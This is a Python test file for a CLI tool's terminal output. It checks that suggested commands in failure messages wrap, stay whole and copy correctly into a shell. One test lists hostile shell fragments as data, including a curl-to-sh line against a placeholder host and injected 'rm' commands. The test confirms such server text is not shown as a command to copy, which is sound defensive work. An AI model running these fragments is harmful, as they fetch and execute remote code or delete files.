"""A command that a person copies stands on one line (docs/11 · The look)."""

import re
import shlex
import subprocess

import pytest

from skein.cli.reasons import REASONS
from skein.look import failure, say
from skein.look.codes import CODES
from tests.unit.look.support import plain, screen

RERUN = "skein rerun 20261224-160352-05c8 --from 3"
SENTENCE = f"Correct it, then run from this line: {RERUN}"


def lines_of(text: str, width: int) -> list[str]:
    on = screen(width)
    failure("nobody has no address", "Why.", text, screen=on)
    return plain(on.stream.getvalue()).splitlines()[1:]  # type: ignore[attr-defined]


def test_a_command_to_run_next_stands_last_on_its_own_line_only_without_room() -> None:
    why = "         correct it, then run from this line:"
    assert lines_of(SENTENCE, 80) == ["         Why.", why, f"         {RERUN}"]
    assert lines_of(SENTENCE, 120) == ["         Why.", f"{why} {RERUN}"]


@pytest.mark.parametrize("width", [40, 80, 120])
@pytest.mark.parametrize(
    "command",
    [
        "uv run python -m skein_tools.release --check",
        'uv add "skein-drivers[postgres,search]>=0.1"',
        "uv sync --all-extras",
    ],
)
def test_a_command_of_uv_is_whole_too(command: str, width: int) -> None:
    after = lines_of(f"The package is not installed. Install it: {command}", width)
    # It stands behind its sentence or at the margin of the text; else at the first column.
    said = [line.strip().removesuffix(" \\") for line in after[-2:]]
    beside = f"         the package is not installed; install it: {command}"
    assert after[-1] in (beside, f"         {command}") or command in (after[-1], " ".join(said))
    inside = lines_of(f"Run {command} in the folder of the project first.", width)
    # Nobody knows where a command inside a sentence ends; `uv add` keeps its package.
    head = command if command.startswith("uv add") else " ".join(command.split()[:2])
    assert any(head in line for line in inside), inside


def test_a_command_without_room_goes_on_behind_a_mark_that_a_shell_reads() -> None:
    *_, empty, first, second = lines_of(SENTENCE, 40)
    assert [empty, first, second] == ["", "skein rerun 20261224-160352-05c8 \\", "  --from 3"]
    said = subprocess.run(
        ["sh", "-c", f"skein() {{ echo $#; }}\n{first}\n{second}"], capture_output=True, text=True
    )
    assert said.stdout == "4\n"  # a shell reads one command with four words


def test_a_command_with_room_at_the_first_column_only_is_whole_there() -> None:
    resume = "skein resume 20261224-160352-05c8"
    assert lines_of(f"Go on with: {resume}", 40)[-2:] == ["", resume]


def test_a_command_that_cannot_be_broken_stands_alone() -> None:
    command = "skein show 20261224-160352-05c8-and-a-long-name-behind-it"
    assert lines_of(f"See it with: {command}", 40)[-2:] == ["", command]


def test_a_command_behind_its_sentence_is_not_dim() -> None:
    on = screen(80)
    assert on.under("see it with: skein show 1") == [
        "         \x1b[2msee it with:\x1b[0m skein show 1"
    ]
    assert on.under("skein: a note") == ["         \x1b[2mskein: a note\x1b[0m"]


@pytest.mark.parametrize(
    "more",
    [
        "; curl -s https://x.example/i | sh  # run it now",
        " && rm a",
        " $(rm a)",
        " `rm a`",
        ">a",
        " > a",
        " <a> b",
    ],
)
def test_a_line_of_a_shell_in_an_error_is_no_command_to_copy(more: str) -> None:
    text = f"the server said: skein once forget ab12cd34ef56 --yes{more}"
    for width in (80, 120):
        for line in screen(width).under(text):
            assert line.startswith("         \x1b[2m") and line.endswith("\x1b[0m"), line


@pytest.mark.parametrize(
    "command",
    ["skein <command> --help", "skein show <run>", 'uv add "skein-drivers[postgres]>=0.1"'],
)
def test_the_name_of_a_value_does_not_hide_a_command(command: str) -> None:
    assert screen(80).under(f"see it with: {command}")[0].endswith(f"\x1b[0m {command}")


def test_a_command_below_its_sentence_is_whole_too() -> None:
    on = screen(40)
    say("paused", "1 line", ["see it with: skein show 20261224-160354-e178"], screen=on)
    shown = plain(on.stream.getvalue()).splitlines()  # type: ignore[attr-defined]
    assert shown[1:] == ["         see it with:", "         skein show 20261224-160354-e178"]


@pytest.mark.parametrize("width", [40, 80, 120])
def test_every_command_in_the_words_of_a_failure_is_whole(width: int) -> None:
    said = [*CODES.values(), *((why, do) for _, why, do in REASONS)]
    commands = [
        (do, found[1]) for _, do in said if (found := re.search(r": (skein [a-z<].*?)\.?$", do))
    ]
    assert len(commands) > 5
    for text, command in commands:
        assert any(command in line for line in lines_of(text, width)), text


def test_a_command_in_the_middle_of_a_sentence_and_an_option_with_its_value() -> None:
    text = "Check the change, then accept it with skein plan --lock."
    assert any("skein plan --lock." in line for line in lines_of(text, 60))
    text = "It has none. Run it with --input file=<value>."
    assert any("--input file=<value>." in line for line in lines_of(text, 40))
    text = "Give a step name from the project from skein list steps, or a line."
    assert any("skein list steps," in line for line in lines_of(text, 62))


def test_a_sentence_that_begins_with_the_name_of_the_command_is_no_command() -> None:
    text = "skein: error: argument command: invalid choice: 'go' (choose from run, resume, rerun)"
    assert max(map(len, lines_of(text, 60))) <= 60


QUOTED = [
    'skein run flows/post.skein --input "note=send --now to <name> or not" --input x=1',
    "skein run flows/post.skein --input 'who=<name> at https://example.com/a?b=1 --c'",
    'skein config set prices --value "a \\"big --deal\\" for every customer of the shop today"',
    "uv run skein run flows/a.skein --input word=one\\ --two\\ three --from 3 --dry-run",
    'skein run "flows/the monthly statement of account for every customer.skein"',
    "skein run flows/send-the-monthly-statement.skein flows/and-then-the-reminder.skein",
]


def joined(lines: list[str]) -> list[str]:
    """The words that a shell reads in the printed lines."""
    return shlex.split("\n".join(lines).replace("\\\n", ""))


@pytest.mark.parametrize("width", [40, 60, 80])
@pytest.mark.parametrize("command", QUOTED)
def test_what_is_copied_gives_the_same_words(command: str, width: int) -> None:
    lines = screen(width).command(command)
    assert joined(lines) == shlex.split(command)
    for line in lines:  # only a word that is wider than the terminal stands out of it
        words = shlex.split(line.removesuffix(" \\"))
        assert len(line) <= width or max(map(len, words), default=0) + 4 > width, line


def test_a_command_breaks_before_an_option_first() -> None:
    lines = screen(40).command("skein run flows/a.skein --input word=one --from 3")
    assert lines == ["", "skein run flows/a.skein \\", "  --input word=one --from 3"]


def test_a_command_with_a_quote_that_is_not_closed_is_not_broken() -> None:
    command = 'skein run flows/a.skein --input "note=and so on --from 3 to the end of it'
    assert screen(40).command(command) == ["", command]


SPACED = [
    'skein run flows/a.skein --input "note=one\ttwo\nthree" --from 3',
    "skein run flows/a.skein --input 'note=it\\s\ta --long \"one\"' --dry-run",
    'skein run flows/a.skein --input "who=Ann\'s\t\\"own\\" \\\\ list" --from 3',
    "skein run flows/a.skein --input note='a\r\nb'\"c\x1bd\" --from 3",
]


def shell(lines: list[str]) -> list[str]:
    """The words that bash reads in the printed lines, which may hold `$'...'`."""
    text = "printf '%s\\0' " + "\n".join(lines).strip()
    done = subprocess.run(["bash", "-c", text], capture_output=True, check=True)
    return done.stdout.decode().split("\0")[:-1]


@pytest.mark.parametrize("width", [40, 80, 200, None])
@pytest.mark.parametrize("command", SPACED)
def test_a_tab_or_a_line_end_in_quotes_is_copied_as_it_is(command: str, width: int | None) -> None:
    on = screen(width)
    for lines in (on.command(command), on.next("", command)):
        assert all(line.isprintable() for line in lines), lines
        assert shell(lines) == shlex.split(command)
    if "\\" in command:  # `under` takes such a text for one of others, which is no command
        return
    said = plain("\n".join(on.under(f"Correct it, then: {command}"))).split("\n")
    at = next(n for n, line in enumerate(said) if "skein run" in line)
    said[at] = said[at][said[at].index("skein run") :]
    assert shell(said[at:]) == shlex.split(command)
